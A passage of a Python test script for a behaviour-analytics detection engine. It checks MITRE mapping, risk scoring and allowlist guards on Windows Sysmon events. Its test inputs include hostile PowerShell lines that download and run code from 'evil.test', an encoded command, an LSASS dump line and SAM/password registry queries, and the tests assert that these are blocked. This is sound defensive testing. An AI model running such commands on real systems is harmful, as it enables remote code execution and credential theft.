            and any("MASQUERADED_LOLBIN" in x or "EVASION_LOLBIN" in x for x in rsn3)
        )
        checks.append((
            "DG-03_anti_masquerading_lolbin_originalfilename",
            dg03_ok,
            f"sev={r3['hybrid_ensemble']['severity']} hard_ev={p3['forensic_evidence']['hard_evasion_lolbin_count']} blocked={blk3} reasons={rsn3[:3]}",
        ))

    # DG-04: Multi-Signal Kill-Chain (%TEMP% + Restricted SACL 4663 -> CRITICAL & blocked)
    f4 = {
        "total_events": 15, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0,
        "off_hours_events": 0, "is_weekend": 0, "avg_hour": 10.0, "unique_processes": 4,
        "process_diversity": 0.27, "unique_targets": 2, "recon_or_admin_cmd_count": 0,
        "object_access_denied_count": 1, "archive_or_nonbrowser_net_count": 0, "admin_cmd_ratio": 0.0,
        "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0,
        "encoded_or_lolbin_count": 1, "unseen_process_count": 1,
    }
    fe4 = {
        "sample_command_lines": [
            "C:\\Users\\andra\\AppData\\Local\\Temp\\x\\tool.exe",
            "EID 4663 AccessDenied C:\\UEBA-Lab\\Restricted\\payroll.csv",
        ],
        "triggered_wazuh_rules": ["67027"],
        "observed_processes": ["tool.exe"],
        "observed_targets": ["C:\\UEBA-Lab\\Restricted\\payroll.csv"],
        "hard_evasion_lolbin_count": 0,
        "ambiguous_temp_exec_count": 1,
    }
    m4 = map_forensic_to_mitre(fe4, f4, "", os_type="windows")
    r4 = engine.evaluate_windows_v3_profiling(
        features_dict=f4, profile_baseline="General_Staff",
        mitre_techniques=m4, forensic_evidence=fe4,
    )
    blk4, _ = check_hard_mitre_guard(m4, fe4, f4, os_type="windows")
    dg04_ok = (
        r4["hybrid_ensemble"]["severity"] == "CRITICAL"
        and r4["hybrid_ensemble"]["combined_risk_score"] >= 91.2
        and blk4 is True
    )
    checks.append((
        "DG-04_temp_plus_crown_jewel_kill_chain",
        dg04_ok,
        f"score={r4['hybrid_ensemble']['combined_risk_score']:.2f} sev={r4['hybrid_ensemble']['severity']} blocked={blk4}",
    ))

    # DG-05: 2-Tier T1059.001 & Lapis 1 check_hard_mitre_guard()
    f5 = {
        "total_events": 12, "logon_count": 1, "privileged_logon_count": 1, "failed_logon_count": 0,
        "off_hours_events": 2, "is_weekend": 0, "avg_hour": 14.0, "unique_processes": 3,
        "process_diversity": 0.25, "unique_targets": 1, "recon_or_admin_cmd_count": 1,
        "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "admin_cmd_ratio": 0.0833,
        "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0,
        "encoded_or_lolbin_count": 0, "unseen_process_count": 0,
    }
    fe5_t2 = {
        "sample_command_lines": [
            "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\ANDRA\\.gemini\\antigravity\\brain\\run.ps1"
        ],
        "triggered_wazuh_rules": ["67027"],
        "observed_processes": ["powershell.exe"],
        "observed_targets": ["C:\\Users\\ANDRA\\.gemini\\antigravity\\brain\\run.ps1"],
        "parent_child_pairs": ["antigravity.exe->powershell.exe"],
        "observed_original_filenames": ["powershell.exe"],
        "hard_evasion_lolbin_count": 0,
        "ambiguous_temp_exec_count": 0,
    }
    m5_t2 = map_forensic_to_mitre(fe5_t2, f5, "", os_type="windows")
    blk5_t2, rsn5_t2 = check_hard_mitre_guard(m5_t2, fe5_t2, f5, os_type="windows")
    r5_t2 = engine.evaluate_windows_v3_profiling(
        features_dict=f5, profile_baseline="Privileged_Staff",
        mitre_techniques=m5_t2, forensic_evidence=fe5_t2,
    )
    hook5 = apply_scoped_allowlist_post_eval(
        r5_t2,
        {
            "agent_id": "WIN-NEW-04", "user_id": "andra", "profile_baseline": "Privileged_Staff",
            "os_type": "windows", "window_start": "2026-12-22T14:00:00+08:00",
            "mitre_techniques": m5_t2, "forensic_evidence": fe5_t2, "features": f5,
        },
        [{
            "rule_id": "al-dg05", "agent_id": "WIN-NEW-04", "user_id": "andra",
            "rule_scope": "entity_only", "is_active": True,
            "match_criteria": {
                "agent_id": "WIN-NEW-04", "user_id": "andra",
                "parent_process": "antigravity.exe", "process_name": "powershell.exe",
                "target_path_prefix": "C:\\Users\\ANDRA\\.gemini\\antigravity\\",
            },
        }],
    )
    # Tier-1 attack dalam jendela yang sama wajib menang & diblokir
    fe5_t1 = dict(fe5_t2, sample_command_lines=[
        fe5_t2["sample_command_lines"][0],
        "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\ANDRA\\.gemini\\antigravity\\brain\\run.ps1; Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.test/x')",
    ])
    m5_t1 = map_forensic_to_mitre(fe5_t1, f5, "", os_type="windows")
    blk5_t1, _ = check_hard_mitre_guard(m5_t1, fe5_t1, f5, os_type="windows")
    t1_entry = next((m for m in m5_t1 if m["technique_id"] == "T1059.001"), {})
    dg05_ok = (
        any(m["technique_id"] == "T1059.001" and m.get("guard_tier") == "context_sensitive" for m in m5_t2)
        and blk5_t2 is False
        and hook5["matched"] is True
        and hook5["result"]["hybrid_ensemble"]["severity"] == "NORMAL"
        and "ALLOWLIST_LEARNED" in hook5["result"]["hybrid_ensemble"]["detection_source"]
        and t1_entry.get("guard_tier") == "hard"
        and blk5_t1 is True
    )
    checks.append((
        "DG-05_2tier_t1059_001_guard_lapis1",
        dg05_ok,
        f"t2_blk={blk5_t2}({rsn5_t2}) hook={hook5['matched']} t1_tier={t1_entry.get('guard_tier')} t1_blk={blk5_t1}",
    ))

    # DG-06: %TEMP% ambigu Approve & Learn + Lapis 2 & 3 Guard (Tolak wildcard/root/<4attr/Users\Public/cred)
    f6 = {
        "total_events": 25, "logon_count": 0, "privileged_logon_count": 0, "failed_logon_count": 0,
        "off_hours_events": 10, "is_weekend": 0, "avg_hour": 2.0, "unique_processes": 3,
        "process_diversity": 0.12, "unique_targets": 1, "recon_or_admin_cmd_count": 0,
        "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "admin_cmd_ratio": 0.0,
        "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0,
        "encoded_or_lolbin_count": 2, "unseen_process_count": 1,
    }
    fe6_ok = {
        "sample_command_lines": ["C:\\Users\\andra\\AppData\\Local\\Temp\\exebox-escape-abc\\exeboxtools\\gdrive.exe --version"],
        "triggered_wazuh_rules": ["67027"],
        "observed_processes": ["gdrive.exe"],
        "observed_targets": ["C:\\Users\\andra\\AppData\\Local\\Temp\\exebox-escape-abc\\exeboxtools\\gdrive.exe"],
        "parent_child_pairs": ["antigravity.exe->gdrive.exe"],
        "observed_original_filenames": ["gdrive.exe"],
        "hard_evasion_lolbin_count": 0,
        "ambiguous_temp_exec_count": 2,
    }
    blk6_ok, _ = check_hard_mitre_guard([], fe6_ok, f6, os_type="windows")
    r6 = engine.evaluate_windows_v3_profiling(
        features_dict=f6, profile_baseline="Privileged_Staff",
        mitre_techniques=[], forensic_evidence=fe6_ok,
    )
    hook6 = apply_scoped_allowlist_post_eval(
        r6,
        {
            "agent_id": "WIN-NEW-04", "user_id": "andra", "profile_baseline": "Privileged_Staff",
            "os_type": "windows", "window_start": "2026-12-22T02:00:00+08:00",
            "mitre_techniques": [], "forensic_evidence": fe6_ok, "features": f6,
        },
        [{
            "rule_id": "al-dg06", "agent_id": "WIN-NEW-04", "user_id": "andra",
            "rule_scope": "entity_only", "is_active": True,
            "match_criteria": {
                "agent_id": "WIN-NEW-04", "user_id": "andra",
                "parent_process": "antigravity.exe", "process_name": "gdrive.exe",
                "target_path_prefix": "C:\\Users\\andra\\AppData\\Local\\Temp\\exebox-escape-abc\\",
            },
        }],
    )
    # Cek validasi Pydantic anti-wildcard & minimal 4 atribut untuk subfolder \AppData\Local\Temp\
    crit_valid_4 = True
    try:
        MatchCriteriaInput(
            agent_id="WIN-NEW-04", user_id="andra", parent_process="antigravity.exe",
            target_path_prefix="C:\\Users\\andra\\AppData\\Local\\Temp\\exebox-escape-abc\\",
        )
    except Exception:
        crit_valid_4 = False
    crit_reject_wc = False
    try:
        MatchCriteriaInput(
            agent_id="WIN-NEW-04", user_id="andra", parent_process="antigravity.exe",
            target_path_prefix="C:\\Users\\andra\\AppData\\Local\\Temp\\*",
        )
    except Exception:
        crit_reject_wc = True
    crit_reject_root = False
    try:
        MatchCriteriaInput(
            agent_id="WIN-NEW-04", user_id="andra", parent_process="antigravity.exe",
            target_path_prefix="C:\\Users\\andra\\AppData\\Local\\Temp\\",
        )
    except Exception:
        crit_reject_root = True
    crit_reject_3attr = False
    try:
        MatchCriteriaInput(
            agent_id="WIN-NEW-04", user_id="andra",
            target_path_prefix="C:\\Users\\andra\\AppData\\Local\\Temp\\exebox-escape-abc\\",
        )
    except Exception:
        crit_reject_3attr = True
    blk6_pub, _ = check_hard_mitre_guard([], dict(fe6_ok, observed_targets=["C:\\Users\\Public\\x.exe"]), f6, os_type="windows")
    blk6_shm, _ = check_hard_mitre_guard([], dict(fe6_ok, observed_targets=["/dev/shm/x"]), f6, os_type="windows")
    blk6_cred, _ = check_hard_mitre_guard([], dict(fe6_ok, sample_command_lines=["lsass.exe dump"]), f6, os_type="windows")
    dg06_ok = (
        blk6_ok is False
        and hook6["matched"] is True
        and hook6["result"]["hybrid_ensemble"]["severity"] == "NORMAL"
        and crit_valid_4 and crit_reject_wc and crit_reject_root and crit_reject_3attr
        and blk6_pub is True and blk6_shm is True and blk6_cred is True
    )
    checks.append((
        "DG-06_temp_approve_learn_guard_lapis2_3",
        dg06_ok,
        f"ok_blk={blk6_ok} hook={hook6['matched']} v4={crit_valid_4} wc={crit_reject_wc} root={crit_reject_root} lt4={crit_reject_3attr} pub={blk6_pub} shm={blk6_shm} cred={blk6_cred}",
    ))

    # DG-07: Toleransi AI IDE -WindowStyle Hidden lokal (#407/#408) vs Hidden + payload berbahaya & T1053.005 (#405)
    f7 = {
        "total_events": 180, "logon_count": 0, "privileged_logon_count": 0, "failed_logon_count": 0,
        "off_hours_events": 180, "is_weekend": 0, "avg_hour": 22.3, "unique_processes": 5,
        "process_diversity": 0.03, "unique_targets": 1, "recon_or_admin_cmd_count": 1,
        "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "admin_cmd_ratio": 0.0056,
        "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0,
        "encoded_or_lolbin_count": 0, "unseen_process_count": 1,
    }
    fe7_probe = {
        "sample_command_lines": [
            'powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command "try { $ErrorActionPreference = \'Stop\'; if ($ExecutionContext.SessionState) { $x = 1 } } catch { } -Confirm:$false"'
        ],
        "triggered_wazuh_rules": ["67027"],
        "observed_processes": ["powershell.exe"],
        "observed_targets": [],
        "parent_child_pairs": ["antigravity ide.exe->powershell.exe"],
        "observed_original_filenames": ["powershell.exe"],
        "hard_evasion_lolbin_count": 0,
        "ambiguous_temp_exec_count": 0,
    }
    m7_probe = map_forensic_to_mitre(fe7_probe, f7, "", os_type="windows")
    blk7_probe, rsn7_probe = check_hard_mitre_guard(m7_probe, fe7_probe, f7, os_type="windows")
    r7_probe = engine.evaluate_windows_v3_profiling(
        features_dict=f7, profile_baseline="Privileged_Staff",
        mitre_techniques=m7_probe, forensic_evidence=fe7_probe,
    )
    hook7 = apply_scoped_allowlist_post_eval(
        r7_probe,
        {
            "agent_id": "WIN-NEW-04", "user_id": "andra", "profile_baseline": "Privileged_Staff",
            "os_type": "windows", "window_start": "2026-12-23T22:00:00+08:00",
            "mitre_techniques": m7_probe, "forensic_evidence": fe7_probe, "features": f7,
        },
        [{
            "rule_id": "al-dg07", "agent_id": "WIN-NEW-04", "user_id": "andra",
            "rule_scope": "entity_only", "is_active": True,
            "match_criteria": {
                "agent_id": "WIN-NEW-04", "user_id": "andra",
                "parent_process": "antigravity ide.exe",
                "process_name": "powershell.exe",
                "command_pattern": "-noprofile -noninteractive -windowstyle hidden",
            },
        }],
    )
    # Kasus berbahaya: Hidden + IEX/DownloadString/Net.WebClient, Hidden + -EncodedCommand, Hidden + irm http://, dan T1053.005
    fe7_bad1 = dict(fe7_probe, sample_command_lines=[
        'powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command "IEX (New-Object Net.WebClient).DownloadString(\'http://evil.test/p.ps1\')"'
    ])
    m7_bad1 = map_forensic_to_mitre(fe7_bad1, f7, "", os_type="windows")
    blk7_bad1, _ = check_hard_mitre_guard(m7_bad1, fe7_bad1, f7, os_type="windows")
    r7_bad1 = engine.evaluate_windows_v3_profiling(
        features_dict=f7, profile_baseline="Privileged_Staff",
        mitre_techniques=m7_bad1, forensic_evidence=fe7_bad1,
    )
    fe7_bad2 = dict(fe7_probe, sample_command_lines=[
        'powershell.exe -WindowStyle Hidden -EncodedCommand UwB0AGEAcgB0AA=='
    ])
    m7_bad2 = map_forensic_to_mitre(fe7_bad2, f7, "", os_type="windows")
    blk7_bad2, _ = check_hard_mitre_guard(m7_bad2, fe7_bad2, f7, os_type="windows")
    fe7_bad3 = dict(fe7_probe, sample_command_lines=[
        'powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command "irm http://evil.test/a.ps1"'
    ])
    m7_bad3 = map_forensic_to_mitre(fe7_bad3, f7, "", os_type="windows")
    blk7_bad3, _ = check_hard_mitre_guard(m7_bad3, fe7_bad3, f7, os_type="windows")
    fe7_sch = dict(fe7_probe, sample_command_lines=[
        'SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE'
    ], observed_processes=["schtasks.exe"])
    m7_sch = map_forensic_to_mitre(fe7_sch, f7, "", os_type="windows")
    blk7_sch, _ = check_hard_mitre_guard(m7_sch, fe7_sch, f7, os_type="windows")
    # Pastikan -WindowStyle Hidden tanpa -NoProfile -NonInteractive tetap Tier-1 hard
    fe7_bare_hid = dict(fe7_probe, sample_command_lines=[
        'powershell.exe -WindowStyle Hidden -Command "Start-Sleep 5"'
    ])
    m7_bare_hid = map_forensic_to_mitre(fe7_bare_hid, f7, "", os_type="windows")
    bare_hid_hard = any(m["technique_id"] == "T1059.001" and m.get("guard_tier") == "hard" for m in m7_bare_hid)
    dg07_ok = (
        any(m["technique_id"] == "T1059.001" and m.get("guard_tier") == "context_sensitive" for m in m7_probe)
        and blk7_probe is False
        and hook7["matched"] is True
        and hook7["result"]["hybrid_ensemble"]["severity"] == "NORMAL"
        and "ALLOWLIST_LEARNED" in hook7["result"]["hybrid_ensemble"]["detection_source"]
        and any(m["technique_id"] == "T1059.001" and m.get("guard_tier") == "hard" for m in m7_bad1)
        and blk7_bad1 is True
        and r7_bad1["hybrid_ensemble"]["severity"] in {"WARNING", "CRITICAL"}
        and blk7_bad2 is True
        and blk7_bad3 is True
        and blk7_sch is True
        and any(m["technique_id"] == "T1053.005" for m in m7_sch)
        and bare_hid_hard is True
    )
    checks.append((
        "DG-07_ai_ide_hidden_probe_2tier_and_schtasks",
        dg07_ok,
        f"probe_blk={blk7_probe}({rsn7_probe}) hook={hook7['matched']} bad=({blk7_bad1},{blk7_bad2},{blk7_bad3}) sch_blk={blk7_sch} bare_hid_hard={bare_hid_hard}",
    ))

    # DG-08: Real-World v1.5/v1.6 (shell launch, reg QUERY inventory, whoami /user, Score Ceiling v1.6, Bug #7-#9)
    with tempfile.TemporaryDirectory() as td8:
        col8 = CrossOSCollector(state_path=Path(td8) / "s8.json", rules_path=ROOT_DIR / "config" / "ueba_rules.json")
        dev_evts = [
            ("10:00:00", "windowsterminal.exe", "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
            ("10:00:05", "antigravity ide.exe", "powershell.exe", r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -noexit -command "try { . \"c:\Users\a\shellIntegration.ps1\" } catch {}"'),
            ("10:00:10", "antigravity ide.exe", "powershell.exe", r'powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command "Get-Location"'),
            ("10:00:15", "antigravity ide.exe", "reg.exe", r"C:\Windows\System32\reg.exe QUERY HKLM\SOFTWARE\Python /reg:64"),
            ("10:00:20", "code.exe", "whoami.exe", r"C:\Windows\System32\whoami.exe /user /fo csv /nh"),
        ]
        for ts_s, par_img, proc_img, cmd_s in dev_evts:
            col8.ingest_line(json.dumps({
                "timestamp": f"2026-12-27T{ts_s}.000+0800",
                "agent": {"id": "005", "name": "WIN-NEW-04"},
                "rule": {"id": "67027", "level": 3},
                "data": {"win": {
                    "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                    "eventdata": {
                        "user": r"WIN-NEW-04\andra",
                        "image": f"C:\\Windows\\System32\\{proc_img}",
                        "parentImage": f"C:\\Program Files\\IDE\\{par_img}",
                        "commandLine": cmd_s,
                    },
                }},
            }))
        b8 = next(iter(col8.open_buckets.values()))
        p8, _ = col8.build_evaluate_payload(b8)
        f8 = p8["features"]
        fe8 = p8["forensic_evidence"]
        m8_clean = map_forensic_to_mitre(
            {"sample_command_lines": [r"C:\Windows\System32\whoami.exe /user /fo csv /nh", r"C:\Windows\System32\reg.exe QUERY HKLM\SOFTWARE\Python /reg:64"]},
            {"total_events": 10, "recon_or_admin_cmd_count": 3, "encoded_or_lolbin_count": 0},
            "", os_type="windows",
        )
        r8_clean = engine.evaluate_windows_v3_profiling(features_dict=f8, profile_baseline="Privileged_Staff", mitre_techniques=m8_clean, forensic_evidence=fe8)

        col8b = CrossOSCollector(state_path=Path(td8) / "s8b.json", rules_path=ROOT_DIR / "config" / "ueba_rules.json")
        bad_evts = [
            ("11:00:00", "cmd.exe", "reg.exe", r"reg.exe QUERY HKLM\SAM"),
            ("11:00:05", "cmd.exe", "reg.exe", r"reg.exe QUERY HKCU\Software\App /f password"),
            ("11:00:10", "cmd.exe", "whoami.exe", r"whoami.exe /all"),
            ("11:00:15", "winword.exe", "whoami.exe", r"C:\Windows\System32\whoami.exe /user /fo csv /nh"),
        ]
        for ts_s, par_img, proc_img, cmd_s in bad_evts:
            col8b.ingest_line(json.dumps({
                "timestamp": f"2026-12-27T{ts_s}.000+0800",
                "agent": {"id": "005", "name": "WIN-NEW-04"},
                "rule": {"id": "67027", "level": 3},
                "data": {"win": {
                    "system": {"eventID": "1", "channel": "Microsoft-Windows-Sysmon/Operational"},
                    "eventdata": {
                        "user": r"WIN-NEW-04\andra",
                        "image": f"C:\\Windows\\System32\\{proc_img}",
                        "parentImage": f"C:\\Program Files\\Office\\{par_img}",
                        "commandLine": cmd_s,
                    },
                }},
            }))
        b8b = next(iter(col8b.open_buckets.values()))
        p8b, _ = col8b.build_evaluate_payload(b8b)
        m8_bad_all = map_forensic_to_mitre({"sample_command_lines": ["whoami.exe /all"]}, {"recon_or_admin_cmd_count": 1}, "", os_type="windows")
        m8_bad_par = map_forensic_to_mitre({"sample_command_lines": ["Sysmon EID 1 Suspicious Lineage winword.exe -> whoami.exe: whoami.exe /user /fo csv /nh"]}, {"recon_or_admin_cmd_count": 1}, "", os_type="windows")

    base_p8 = {"total_events": 40, "logon_count": 1, "privileged_logon_count": 2, "failed_logon_count": 0, "off_hours_events": 10, "is_weekend": 1, "avg_hour": 22.0, "unique_processes": 12, "process_diversity": 0.3, "unique_targets": 2, "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 2}
    r8_ceil_ok = engine.evaluate_windows_v3_profiling(features_dict={**base_p8, "recon_or_admin_cmd_count": 6, "admin_cmd_ratio": 0.25}, profile_baseline="Privileged_Staff", mitre_techniques=[], forensic_evidence={})
    r8_ceil_r9 = engine.evaluate_windows_v3_profiling(features_dict={**base_p8, "recon_or_admin_cmd_count": 9, "admin_cmd_ratio": 0.25}, profile_baseline="Privileged_Staff", mitre_techniques=[], forensic_evidence={})
    r8_ceil_rat = engine.evaluate_windows_v3_profiling(features_dict={**base_p8, "recon_or_admin_cmd_count": 4, "admin_cmd_ratio": 0.45}, profile_baseline="Privileged_Staff", mitre_techniques=[], forensic_evidence={})

    from backend.inference_engine import apply_two_hop_attribution
    fe8_t2 = apply_two_hop_attribution(
        r8_clean, [],
        {"triggered_wazuh_rules": ["67027"], "attributed_commands": [{"ts": "10:00:10", "process": "powershell.exe", "parent": "antigravity ide.exe", "cmd": 'powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command "Get-Location"', "triggered_features": [], "risk_level": "AMBIGUOUS"}]},
        os_type="windows",
    )
    ac8 = fe8_t2.get("attributed_commands") or [{}]
    bug7_ok = ("COLD_START_MITRE" not in (ac8[0].get("score_drivers") or [])) and (len(fe8_t2["command_chains"]["tactic_sequence"]) == 0)

    from backend.telegram_service import _render_inline_md_html
    llm_src = (ROOT_DIR / "backend" / "llm_explainer.py").read_text(encoding="utf-8")
    bug8_ok = 'DILARANG KERAS menyebut akun sudah \\"MATURE\\"' in llm_src
    tg_md = _render_inline_md_html("Halo **tebal** dan rusak**")
    bug9_ok = ("<b>tebal</b>" in tg_md) and ("**" not in tg_md)

    dg08_ok = (
        f8.get("recon_or_admin_cmd_count", 0) == 0
        and f8.get("encoded_or_lolbin_count", 0) == 0
        and m8_clean == []
        and r8_clean["hybrid_ensemble"]["severity"] == "NORMAL"
        and p8b["features"].get("recon_or_admin_cmd_count", 0) >= 3
        and any(m["technique_id"] == "T1087" for m in m8_bad_all)
        and any(m["technique_id"] == "T1087" for m in m8_bad_par)
        and r8_ceil_ok["hybrid_ensemble"]["combined_risk_score"] < 65.0
        and r8_ceil_r9["hybrid_ensemble"]["combined_risk_score"] >= 65.0
        and r8_ceil_rat["hybrid_ensemble"]["combined_risk_score"] >= 65.0
        and bug7_ok and bug8_ok and bug9_ok
    )
    checks.append((
        "DG-08_real_world_v16_dev_tuning_and_bug_fixes",
        dg08_ok,
        f"clean_r={f8.get('recon_or_admin_cmd_count')} clean_e={f8.get('encoded_or_lolbin_count')} bad_r={p8b['features'].get('recon_or_admin_cmd_count')} ceil=({r8_ceil_ok['hybrid_ensemble']['combined_risk_score']},{r8_ceil_r9['hybrid_ensemble']['combined_risk_score']},{r8_ceil_rat['hybrid_ensemble']['combined_risk_score']}) bugs=({bug7_ok},{bug8_ok},{bug9_ok})",
    ))

    # DG-09: Revisi v1.7 — EID 13 sihost.exe CurrentVersion\RunNotification tidak memicu T1547.001,
    # sedangkan CurrentVersion\Run\OfficeSyncHelper (termasuk di jendela campuran) tetap 100% terdeteksi.
    with tempfile.TemporaryDirectory() as td9:
        col9 = CrossOSCollector(state_path=Path(td9) / "s9.json", rules_path=ROOT_DIR / "config" / "ueba_rules.json")
        col9.ingest_line(json.dumps({
            "timestamp": "2026-12-27T15:00:00.000+0800",
            "agent": {"id": "006", "name": "WIN-DEMO-GUI"},
            "rule": {"id": "61614", "level": 3},
            "data": {"win": {
                "system": {"eventID": "13", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": r"WIN-DEMO-GUI\Administrator",
                    "image": r"C:\Windows\system32\sihost.exe",
                    "targetObject": r"HKU\S-1-5-21-1389257301-3577925207-3578517684-500\Software\Microsoft\Windows\CurrentVersion\RunNotification\VMware User Process",
                },
            }},
        }))
        p9_rn_ok = (len(col9.open_buckets) == 0)
        # Uji jendela campuran: RunNotification + Run\OfficeSyncHelper asli -> persist=1 & T1547.001
        col9.ingest_line(json.dumps({
            "timestamp": "2026-12-27T15:02:00.000+0800",
            "agent": {"id": "006", "name": "WIN-DEMO-GUI"},
            "rule": {"id": "61614", "level": 3},
            "data": {"win": {
                "system": {"eventID": "13", "channel": "Microsoft-Windows-Sysmon/Operational"},
                "eventdata": {
                    "user": r"WIN-DEMO-GUI\user_01",
                    "image": r"C:\Windows\System32\reg.exe",
                    "targetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OfficeSyncHelper",
                },
            }},
        }))
        b9 = next(iter(col9.open_buckets.values()))
        p9, _ = col9.build_evaluate_payload(b9)
        m9_rn_only = map_forensic_to_mitre(
            {"sample_command_lines": [r"EID 13 (Microsoft-Windows-Sysmon/Operational) Persistence/AccountMod HKU\S-1-5-21-1389257301-3577925207-3578517684-500\Software\Microsoft\Windows\CurrentVersion\RunNotification\VMware User Process"]},
            {"persistence_or_account_mod_count": 0}, "", os_type="windows",
        )
        m9_mixed = map_forensic_to_mitre(
            {"sample_command_lines": [
                r"EID 13 (Microsoft-Windows-Sysmon/Operational) Persistence/AccountMod HKU\...\Software\Microsoft\Windows\CurrentVersion\RunNotification\VMware User Process",
                r"EID 13 (Microsoft-Windows-Sysmon/Operational) Persistence/AccountMod HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OfficeSyncHelper",
            ]},
            {"persistence_or_account_mod_count": 1}, "", os_type="windows",
        )
    xml_rn_txt = (ROOT_DIR / "infra" / "windows_agent" / "sysmon_ueba_v3.xml").read_text(encoding="utf-8")
    xml_rn_exact = (
        r"\Microsoft\Windows\CurrentVersion\Run\</TargetObject>" in xml_rn_txt
        and r"\Microsoft\Windows\CurrentVersion\RunOnce\</TargetObject>" in xml_rn_txt
        and r"\CurrentVersion\RunNotification\</TargetObject>" in xml_rn_txt
    )
    dg09_ok = (
        p9_rn_ok
        and p9["features"].get("persistence_or_account_mod_count", 0) == 1
        and m9_rn_only == []
        and any(m["technique_id"] == "T1547.001" for m in m9_mixed)
        and xml_rn_exact
    )
    checks.append((
        "DG-09_eid13_run_notification_3layer_fix",
        dg09_ok,
        f"rn_dropped={p9_rn_ok} run_persist={p9['features'].get('persistence_or_account_mod_count')} m_rn={len(m9_rn_only)} m_mix={len(m9_mixed)} xml_ok={xml_rn_exact}",
    ))

    # MT-01 s/d MT-03: Risk-Tiered Single-MITRE Escalation (ADS Revisi v1.1 / v1.8) + LLM Cold-Start Guard Honest Status
    from backend.llm_explainer import _format_baseline_status_human as _fmt_bl_status

    base_mt_feats = {
        "total_events": 12, "logon_count": 0, "privileged_logon_count": 0, "failed_logon_count": 0,
        "off_hours_events": 0, "is_weekend": 0, "avg_hour": 10.0, "unique_processes": 3,
        "process_diversity": 0.25, "unique_targets": 1, "recon_or_admin_cmd_count": 1,
        "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "admin_cmd_ratio": 0.08,
        "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0,
        "encoded_or_lolbin_count": 0, "unseen_process_count": 0,
    }
    esc_pol = rules_registry.get_mitre_escalation_policy()
    # MT-01: 1 Discovery ringan tunggal atau 1 Execution Tier-2 context_sensitive tanpa dampak berat -> NOTICE (65.0-78.4)
    mt01_disc = engine.evaluate_windows_v3_profiling(
        features_dict=base_mt_feats, profile_baseline="General_Staff",
        mitre_techniques=[{"technique_id": "T1082", "name": "System Information Discovery", "tactic": "Discovery", "guard_tier": "context_sensitive", "matched_indicator": "systeminfo"}],
        forensic_evidence={"sample_command_lines": ["systeminfo"], "triggered_wazuh_rules": ["67027"]},
    )
    mt01_t2 = engine.evaluate_windows_v3_profiling(
        features_dict=base_mt_feats, profile_baseline="Privileged_Staff",
        mitre_techniques=[{"technique_id": "T1059.001", "name": "PowerShell Local Probe", "tactic": "Execution", "guard_tier": "context_sensitive", "matched_indicator": "-windowstyle hidden"}],
        forensic_evidence={"sample_command_lines": ["powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command exit 0"], "triggered_wazuh_rules": ["67027"]},
    )
    mt01_ok = (
        esc_pol["single_discovery_score_cap"] == 78.4
        and 65.0 <= mt01_disc["hybrid_ensemble"]["combined_risk_score"] <= 78.4
        and mt01_disc["hybrid_ensemble"]["severity"] == "NOTICE"
        and 65.0 <= mt01_t2["hybrid_ensemble"]["combined_risk_score"] <= 78.4
        and mt01_t2["hybrid_ensemble"]["severity"] == "NOTICE"
    )
    checks.append((
        "MT-01_single_discovery_or_tier2_notice",
        mt01_ok,
        f"disc=({mt01_disc['hybrid_ensemble']['combined_risk_score']},{mt01_disc['hybrid_ensemble']['severity']}) t2=({mt01_t2['hybrid_ensemble']['combined_risk_score']},{mt01_t2['hybrid_ensemble']['severity']})",
    ))

    # MT-02: 1 teknik High-Severity / Atomic tunggal (T1053.005) tanpa rantai -> WARNING >= 78.5
    mt02_feats = dict(base_mt_feats, persistence_or_account_mod_count=1)
    mt02_res = engine.evaluate_windows_v3_profiling(
        features_dict=mt02_feats, profile_baseline="Privileged_Staff",
        mitre_techniques=[{"technique_id": "T1053.005", "name": "Scheduled Task/Job", "tactic": "Persistence", "guard_tier": "hard", "matched_indicator": "schtasks /change"}],
        forensic_evidence={"sample_command_lines": ["SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE"], "triggered_wazuh_rules": ["67027"]},
    )
    # Cek status LLM jujur saat MATURE data + COLD_START_GUARD
    llm_cs_status = _fmt_bl_status(
        {"baseline_status": "MATURE", "clean_window_count": 62, "observation_days": 9},
        detection_source="COLD_START_GUARD (windows_v3 Rule + MITRE Profiling)",
    )
    mt02_ok = (
        mt02_res["hybrid_ensemble"]["combined_risk_score"] >= 78.5
        and mt02_res["hybrid_ensemble"]["severity"] in {"WARNING", "CRITICAL"}
        and "COLD_START_GUARD" in llm_cs_status
        and "model ML belum aktif" in llm_cs_status
    )
    checks.append((
        "MT-02_single_high_severity_atomic_and_llm_guard",
        mt02_ok,
        f"t1053=({mt02_res['hybrid_ensemble']['combined_risk_score']},{mt02_res['hybrid_ensemble']['severity']}) llm_cs_ok={'model ML belum aktif' in llm_cs_status}",
    ))

    # MT-03: Multi-Taktik (>= 2 taktik berbeda dalam 1 jendela) -> >= 85.0 (dan >= 91.5 bila >= 3 / taktik kritis)
    mt03_2t = engine.evaluate_windows_v3_profiling(
